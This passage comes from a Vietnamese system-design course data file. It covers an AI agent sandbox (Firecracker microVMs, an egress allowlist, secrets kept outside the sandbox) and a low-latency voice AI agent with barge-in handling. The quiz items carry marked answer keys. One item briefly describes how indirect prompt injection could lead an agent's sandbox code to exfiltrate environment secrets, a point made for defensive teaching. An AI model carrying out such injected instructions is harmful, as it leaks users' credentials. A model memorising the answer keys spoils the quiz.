      { id: 'ma-vm', label: 'Warm Pool Firecracker MicroVMs', shortRole: 'Hardware-Isolated Sandboxes', tier: 'cache', x: 48, y: 68, color: 'rose', whatIsUsed: 'Duy trì sẵn một **Warm Pool** các Firecracker MicroVM đã boot từ memory snapshot (`< 125ms` sẵn sàng!), có kernel Linux riêng biệt, giới hạn cứng cgroups CPU/RAM/Disk & tự hủy sau khi xong phiên!', methodApplied: 'Pre-Warmed Snapshot Pooling + Hardware Virtualization Isolation.', dataStructureInside: 'FIFO Warm VM Pool + OverlayFS Copy-on-Write Rootfs.', whyHere: 'Docker dùng chung Linux Kernel với máy chủ (dễ dính container escape CVE); Firecracker tạo ranh giới ảo hóa KVM cấp phần cứng siêu nhẹ (chỉ ~5MB RAM overhead)!', tradeOffs: 'Cần Bare-Metal instances hỗ trợ KVM (như AWS `.metal` hoặc nested virt).', failureMitigation: 'Hard timeout 30s/lệnh + tự động tiêu hủy VM bị treo và cấp VM sạch mới.' },
      { id: 'ma-net', label: 'Egress Proxy & Artifact Store', shortRole: 'Domain Allowlist + S3 Snapshots', tier: 'storage', x: 84, y: 48, color: 'emerald', whatIsUsed: 'Mọi gói tin đi ra từ MicroVM đều phải qua Egress Proxy chặn IP nội bộ RFC1918/Metadata và chỉ mở domain được phép (npm/PyPI/GitHub); lưu file output & workspace snapshot ra S3.', methodApplied: 'Zero-Trust Network Egress + Workspace Snapshotting.', dataStructureInside: 'CIDR Denylist + Domain Allowlist + S3 Blob Store.', whyHere: 'Chống SSRF tấn công mạng nội bộ đám mây và chống tuồn dữ liệu (Data Exfiltration).', tradeOffs: 'Cần cấu hình allowlist rõ ràng cho từng dự án khách hàng.', failureMitigation: 'Kill-switch ngắt mạng tức thì khi phát hiện lưu lượng bất thường.' },
    ],
    edges: [
      { from: 'ma-orch', to: 'ma-auth', label: 'Tool Call + Policy' },
      { from: 'ma-orch', to: 'ma-vm', label: 'Exec Code in MicroVM' },
      { from: 'ma-vm', to: 'ma-net', label: 'Filtered Egress / S3' },
      { from: 'ma-auth', to: 'ma-net', label: 'Audit & External API', async: true },
    ],
    capacity: { dauMillions: 1, writesPerUserPerDay: 20, readWriteRatio: 5, payloadBytes: 4096, retentionYears: 1, notes: 'Với 100K phiên Agent đồng thời nhưng chỉ ~10% đang thực thi code ở 1 thời điểm: chỉ cần ~10K MicroVM active (~200 máy bare-metal) nhờ **Durable Suspend** giải phóng VM khi Agent đang chờ LLM hoặc chờ con người!' },
    scenarios: [
      {
        id: 'aisd94-q1',
        question: 'Tại sao KHÔNG ĐƯỢC truyền trực tiếp `STRIPE_SECRET_KEY` hay `GITHUB_TOKEN` vào biến môi trường bên trong Sandbox chạy code của AI Agent?',
        context: 'Thiết kế Bảo mật Sandbox tại OpenAI, Anthropic, E2B và Vercel Sandbox.',
        options: [
          { id: 'a', label: 'Vì mã độc từ thư viện npm hoặc Indirect Prompt Injection trong file repo có thể đọc sạch `process.env` và tuồn key ra ngoài! Phải đặt secret ở **Tool Proxy bên ngoài Sandbox**, chỉ cho phép các hành động đã duyệt policy!', isBest: true, critique: 'CHUẨN BẢO MẬT ZERO-TRUST! Tách biệt Execution Sandbox khỏi Credential Vault là nguyên tắc bất di bất dịch của nền tảng AI Agent!' },
          { id: 'b', label: 'Vì Firecracker MicroVM không hỗ trợ biến môi trường.', isBest: false, critique: 'Firecracker chạy Linux hoàn chỉnh nên hỗ trợ đầy đủ env vars; lý do là ngăn rò rỉ bí mật do Untrusted Code / Prompt Injection.' },
        ],
      },
    ],
    deepDiveChecklist: [
      { topic: 'Cô lập Untrusted AI Code', whatToMention: 'Firecracker MicroVM (KVM separate kernel) + Warm Snapshot Pool (<150ms) + Egress Allowlist.', pattern: 'Hardware Sandbox' },
      { topic: 'Bền bỉ qua Crash & Chờ HITL', whatToMention: 'Durable Execution (Event-Sourced Step Checkpointing) — không gọi lại các bước LLM đã xong.', pattern: 'Durable Workflows' },
      { topic: 'Bảo vệ Secrets của doanh nghiệp', whatToMention: 'Zero-Secret Sandbox + Credential-Injecting Tool Proxy + HITL Gate.', pattern: 'Zero-Trust Tool Auth' },
    ],
  },
  {
    id: 'ai-sd-voice-ai-agent',
    number: 95,
    track: 'ai-system-design',
    topic: 'Multimodal & Real-Time AI',
    title: 'Real-Time Voice AI Agent (< 500ms Latency)',
    subtitle: 'Kiến trúc đàm thoại tự nhiên WebRTC + Silero VAD Ngắt lời (Barge-In) + Streaming Pipeline ASR → LLM → TTS',
    difficulty: 'Hard',
    companies: ['OpenAI (Realtime)', 'LiveKit', 'ElevenLabs', 'Google'],
    primaryPattern: 'WebRTC UDP Media + Streaming Pipelining (ASR → Sentence-Chunked LLM → Streaming TTS) + Barge-In Cancellation',
    techniques: ['WebRTC UDP (Not HTTP!)', 'VAD Endpointing & Barge-In', 'Sentence-Boundary Pipelining', 'Acoustic Echo Cancellation', 'Pipeline Cancellation Token'],
    estimatedMinutes: 45,
    scaleTarget: '500K Concurrent Calls • Mouth-to-Ear Latency < 500ms',
    description:
      'Con người cảm thấy cuộc gọi bị **khựng / robot** ngay khi độ trễ phản hồi vượt quá **500–700ms**! Nếu bạn làm tuần tự ngây thơ: *Đợi nói xong (0ms) → Ghi file MP3 gửi Whisper (800ms) → Đợi LLM sinh hết câu (2,000ms) → Đợi TTS tạo hết file âm thanh (900ms)* = **3.7 GIÂY** (thảm họa hoàn toàn!). Hãy thiết kế kiến trúc Voice AI phản hồi trong **< 500ms** và biết **im lặng ngay lập tức khi người dùng ngắt lời (Barge-In)**!',
    functionalReqs: [
      'Đàm thoại 2 chiều tự nhiên độ trễ dưới 500ms (từ lúc người dùng dứt lời tới lúc nghe âm tiết đầu tiên).',
      'Hỗ trợ **Barge-In**: khi AI đang nói mà người dùng cắt ngang `"Khoan đã!"`, AI lập tức ngừng phát trong `< 100ms` và lắng nghe câu mới!',
    ],
    nonFunctionalReqs: [
      'Dùng giao thức thời gian thực chịu mất gói (WebRTC / UDP) thay vì TCP HTTP.',
      'Chặt nhỏ độ trễ theo từng phân đoạn song song (Pipelining) thay vì chờ toàn bộ!',
    ],
    signals: [
      { trigger: 'Độ trễ nối tiếp 3 mô hình AI (`ASR + LLM + TTS`) vượt 3 giây nhưng ngân sách chỉ có `500ms`!', meaning: 'KHÔNG BAO GIỜ chờ mô hình trước xong 100%! Phải **Streaming Pipeline chồng lấn**: vừa nghe từng gói 20ms là ASR đã dịch dở; LLM vừa nhả ra **cụm 5–8 từ / dấu phẩy đầu tiên** là đẩy thẳng sang Streaming TTS phát âm thanh ngay lập tức!', leadsTo: 'WebRTC SFU -> VAD + Streaming ASR -> Token-Streaming LLM -> Sentence-Chunked Streaming TTS + Abort Controller' },
    ],
    nodes: [
      { id: 'va-rtc', label: 'WebRTC Media Edge (SFU)', shortRole: 'UDP 20ms Audio Frames + AEC', tier: 'edge', x: 10, y: 48, color: 'cyan', whatIsUsed: 'LiveKit / WebRTC gửi gói âm thanh Opus **20ms** qua UDP kèm **AEC (Acoustic Echo Cancellation)** lọc bỏ tiếng loa của chính AI để micro không tự nghe lại giọng mình!', methodApplied: 'Low-Latency UDP Media Transport + Edge Co-location.', dataStructureInside: 'Jitter Buffer + RTP Opus Audio Stream.', whyHere: 'TCP bị lỗi Head-of-Line Blocking khi mạng 4G rớt 1 gói tin (khựng cả đoạn thoại); UDP bỏ qua 1 gói 20ms và đi tiếp mượt mà!', tradeOffs: 'Thiết lập signaling ICE/STUN/TURN phức tạp hơn WebSocket nhưng là chuẩn duy nhất cho đàm thoại dưới 500ms.', failureMitigation: 'Đặt Edge PoP gần người dùng + fallback TURN TLS khi gặp firewall doanh nghiệp.' },
      { id: 'va-vad', label: 'VAD & Turn-Taking Detector', shortRole: 'Silero VAD + Semantic Endpointing', tier: 'service', x: 34, y: 20, color: 'amber', whatIsUsed: 'Chạy mô hình siêu nhẹ **Silero VAD (<2ms)** phát hiện giọng người + **Semantic Turn Detector** (phân biệt `"Ừm..."` đang ngập ngừng suy nghĩ với đã nói hết câu!). Kích hoạt **Barge-In AbortSignal** ngay khi người dùng cắt lời!', methodApplied: 'Interruptible Pipeline Control (`AbortController`).', dataStructureInside: '20ms Audio Frame Ring Buffer + Cancellation Token.', whyHere: 'Nếu chỉ chờ im lặng cố định 1,000ms sẽ bị chậm 1 giây; Semantic Endpointing chốt dứt câu chỉ sau **~180ms**!', tradeOffs: 'Cắt quá nhanh dễ cướp lời người nói chậm -> kết hợp cả âm học lẫn ngữ nghĩa câu chưa trọn vẹn.', failureMitigation: 'Gửi tín hiệu `CLEAR_AUDIO_BUFFER` xuống WebRTC client ngay khi kích Barge-In!' },
      { id: 'va-asr', label: 'Streaming ASR (Deepgram / Whisper)', shortRole: 'Real-Time Partial Transcripts', tier: 'service', x: 36, y: 70, color: 'emerald', whatIsUsed: 'Nhận luồng âm thanh liên tục qua WebSocket và trả về từng từ ngay khi người dùng ĐANG nói -> khi VAD báo dứt câu, **95% văn bản đã được dịch sẵn từ trước** (chỉ tốn thêm ~80ms hoàn tất từ cuối)!', methodApplied: 'Incremental Streaming Speech Recognition.', dataStructureInside: 'Sliding Audio Window + Interim/Final Transcript Events.', whyHere: 'Biến độ trễ ASR từ 800ms xuống còn ~80–120ms sau lúc dứt câu!', tradeOffs: 'Chi phí giữ kết nối WebSocket mở suốt cuộc gọi.', failureMitigation: 'Dual-provider failover (Deepgram ↔ AssemblyAI).' },
      { id: 'va-llm', label: 'Low-TTFT Streaming LLM + Sentence Chunker', shortRole: 'TTFT ~180ms + Clause Splitter', tier: 'cache', x: 66, y: 48, color: 'violet', whatIsUsed: 'Gọi model TTFT siêu nhanh (Flash/Mini + Prefix Cache), **tách cụm ngay tại dấu phẩy / dấu chấm đầu tiên** (`"Chào anh,"`) để bơm ngay sang TTS trong khi LLM vẫn đang sinh vế sau!', methodApplied: 'Clause-Level Streaming Pipelining.', dataStructureInside: 'SSE Token Stream Parser (#80) + Punctuation Boundary Buffer.', whyHere: 'Nếu đợi LLM sinh hết 3 câu mất 1,800ms; chỉ đợi 5 từ đầu tiên chỉ mất **~220ms**!', tradeOffs: 'Cắt cụm quá ngắn (từng 1–2 từ) làm giọng TTS mất ngữ điệu tự nhiên -> cắt tối thiểu 4–6 từ hoặc dấu câu đầu.', failureMitigation: 'Bắt `AbortSignal` từ Barge-In để ngắt stream LLM ngay lập tức, tránh tốn token vô ích!' },
      { id: 'va-tts', label: 'Streaming TTS (WebSocket Audio)', shortRole: 'TTFB ~120ms PCM Frames', tier: 'storage', x: 89, y: 48, color: 'rose', whatIsUsed: 'Nhận từng cụm câu text qua WebSocket và đẩy ngược từng gói âm thanh PCM đầu tiên về WebRTC chỉ sau **~100–150ms**!', methodApplied: 'Chunked Text-to-Speech Streaming.', dataStructureInside: 'Audio Playback Queue (có lệnh flush tức thì khi Barge-In).', whyHere: 'Tổng ngân sách độ trễ: `180ms (VAD+ASR tail) + 200ms (LLM TTFT+clause) + 120ms (TTS TTFB) ≈ 480ms` — ĐẠT CHUẨN ĐÀM THOẠI TỰ NHIÊN!', tradeOffs: 'Native Speech-to-Speech Models (như GPT-4o Realtime / Gemini Live) gộp luôn ASR+LLM+TTS thành 1 mô hình duy nhất để hạ xuống ~250–300ms và hiểu được cả giọng điệu/cảm xúc!', failureMitigation: 'Chèn câu đệm tự nhiên (`"Để mình kiểm tra chút nhé..."`) khi Agent cần gọi Tool DB tốn > 1 giây!' },
    ],
    edges: [
      { from: 'va-rtc', to: 'va-vad', label: '20ms Audio' },
      { from: 'va-rtc', to: 'va-asr', label: 'Audio Stream' },
      { from: 'va-vad', to: 'va-llm', label: 'End-of-Turn / Abort', async: true },
      { from: 'va-asr', to: 'va-llm', label: 'Final Transcript' },
      { from: 'va-llm', to: 'va-tts', label: 'First Clause Stream' },
      { from: 'va-tts', to: 'va-rtc', label: 'Audio Out (UDP)' },
    ],
    capacity: { dauMillions: 2, writesPerUserPerDay: 5, readWriteRatio: 1, payloadBytes: 1024, retentionYears: 1, notes: 'Ngân sách 500ms chia chặt từng miligiây: Network WebRTC (40ms) + VAD Endpointing & ASR finalization (160ms) + LLM TTFT & 1st clause (180ms) + TTS TTFB (120ms) = **500ms**!' },
    scenarios: [
      {
        id: 'aisd95-q1',
        question: 'Người dùng đang nghe AI đọc một đoạn giải thích dài 15 giây, bỗng ngắt lời nói `"Dừng lại, đổi sang vé khứ hồi đi"`. Hệ thống phải thực hiện chuỗi hành động nào để xử lý Barge-In hoàn hảo?',
        context: 'Xử lý Ngắt lời (Barge-In) trong Voice AI thực chiến.',
        options: [
          { id: 'a', label: 'Kích hoạt `AbortSignal` hủy ngay luồng LLM & TTS đang chạy, gửi lệnh **flush hàng đợi âm thanh** ở WebRTC output, và **cắt ngắn tin nhắn `assistant` trong lịch sử chat về ĐÚNG phần chữ đã thực sự phát ra loa** trước lúc bị ngắt!', isBest: true, critique: 'XUẤT SẮC TỪNG CHI TIẾT! Rất nhiều kỹ sư quên bước thứ 3 (truncating assistant context theo audio timestamp đã phát) -> khiến LLM tưởng mình đã đọc hết đoạn sau mà người dùng thực tế chưa hề nghe!' },
          { id: 'b', label: 'Chờ AI đọc nốt câu đang nói dở rồi mới xử lý yêu cầu mới.', isBest: false, critique: 'Tạo trải nghiệm cực kỳ khó chịu kiểu tổng đài tự động cũ kỹ.' },
        ],
      },
    ],
    deepDiveChecklist: [
      { topic: 'Phá vỡ mốc 500ms', whatToMention: 'WebRTC UDP + Streaming ASR + Clause-Chunked LLM + Streaming TTS (hoặc Native Audio-to-Audio model).', pattern: 'End-to-End Streaming Pipeline' },
      { topic: 'Xử lý Barge-In chuẩn xác', whatToMention: 'VAD + AEC + AbortController hủy LLM/TTS + Flush audio buffer + Cắt lịch sử chat theo đoạn đã phát.', pattern: 'Interruptible Turn-Taking' },
      { topic: 'Che độ trễ khi gọi Tool chậm', whatToMention: 'Filler speech tự nhiên ("Chờ mình tra đơn hàng nhé...") trong lúc gọi API backend.', pattern: 'Perceived Latency Masking' },
    ],
  },
];
